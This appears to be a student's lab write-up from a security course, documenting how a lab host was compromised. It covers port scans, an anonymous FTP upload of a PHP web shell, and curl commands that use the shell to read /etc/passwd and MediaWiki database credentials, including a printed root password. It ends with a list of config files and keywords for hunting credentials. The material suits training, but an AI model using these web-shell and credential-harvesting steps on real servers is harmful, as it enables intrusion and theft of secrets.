# Exploiting pippin.shire.org (10.0.5.25)

First, I scanned all open ports
* `sudo nmap -sV 10.0.5.25`
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/5a2190c3-facf-488c-9d0f-df02099a77e7)

Then I took those open ports and ran a detailed scan against them
* `sudo nmap -p 21,22,80 -A 10.0.5.25`
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/0c4dd348-f61d-4cff-a952-fcf08ecd0f8b)

The detailed scan revealed a web service
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/81b04b1c-058e-4e6a-9ca6-f2010b6fc3a5)

## Exploiting FTP
* We saw that FTP (port 21) was one of the open ports listed on the detailed scan, there is a known [exploit](https://book.hacktricks.xyz/network-services-pentesting/pentesting-ftp) with FTP.

[Source](https://book.hacktricks.xyz/network-services-pentesting/pentesting-ftp)
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/3ca125ce-8101-494e-9390-b971a1e8e918)

Steps:

1. FTP to the scanned IP using the anonymous user 
   1. Format: it works just like SSH `ftp <user>@<IP>`
   1. What I used`ftp anonymous@10.0.5.25`
2. Choose a directory to move into `cd upload`
3. Then to move the test file I moved to a local directory
   1. `lcd ~/sec-350/tech-journal/sec-350/week7/`
   2. `put supersecrettestfile.txt` to move the file
   3. `ls` to confirm

* I then repeated to process to make a backdoor on the web server
1. Used the simple php backdoor provided by Kali at `/usr/share/webshells/php/simple-backdoor.php`
   1. Used `cp` to copy the backdoor to my tech journal under a different name `cp simple-backdoor.php ~/sec-350/tech-journal/sec-350/week7/Deane_BD.php`
2. I then repeated the same process
   1. `ftp anonymous@10.0.5.25`
   2. `cd upload`
   3. `lcd ~/sec-350/tech-journal/sec-350/week7/`
   4. `put Deane_BD.php`
3. To test this either curl the web server or directly search it with `curl http://10.0.5.25/upload/Deane_BD.php?cmd=cat+/etc/passwd`

![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/a6779abb-1ead-4cad-bf8f-f3573d254090)

## Sensitive data on mediawiki

Results:
```
## Database settings
$wgDBtype = "mysql";
$wgDBserver = "localhost";
$wgDBname = "mediawiki";
$wgDBuser = "root";
$wgDBpassword = "1Tookie";
```
### Way 1

Use `ls` and `cat` to move around the web server until you find `LocalSetting.php` this is where the user DB username and password are stored FOR MEDIAWIKIS
* `curl http://10.0.5.25/upload/Deane_BD.php?cmd=cat+/var/www/html/LocalSettings.php`

### Way 2

Use `grep` to search for keywords like wgDBpassword
* `curl http://10.0.5.25/upload/Deane_BD.php?cmd=grep+-r+"wgDBuser"+/var/www/`
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/63fcf95b-39cb-47a4-8b03-691736cacc45)
* `curl http://10.0.5.25/upload/Deane_BD.php?cmd=grep+-r+"wgDBpassword"+/var/www/`
![image](https://github.com/Duncanqwe/SEC-335/assets/70866959/17b69e15-d4ad-4dda-a15e-b337110ccc7e)

```
## Common Configuration Files
- config.php
- db.php
- settings.php
- wp-config.php (for WordPress)
- LocalSettings.php (for MediaWiki)
- .env files (used in many modern applications)

## Common Keywords
- DB_PASS
- DB_PASSWORD
- MYSQL_PASSWORD
- sql_pass
- database_password
```


